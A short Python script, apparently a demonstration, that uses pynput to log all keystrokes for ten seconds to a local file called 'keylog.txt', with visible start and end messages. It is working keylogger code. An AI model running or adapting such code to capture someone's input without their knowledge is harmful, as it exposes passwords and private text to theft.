from pynput import keyboard
import time

log_file = "keylog.txt"

def on_press(key):
    with open(log_file, "a") as f:
        f.write(str(key) + "\n")

print("🔴 Logging for 10 seconds... Type anything!")
listener = keyboard.Listener(on_press=on_press)
listener.start()
time.sleep(10)
listener.stop()
print("✅ Done. Check 'keylog.txt'")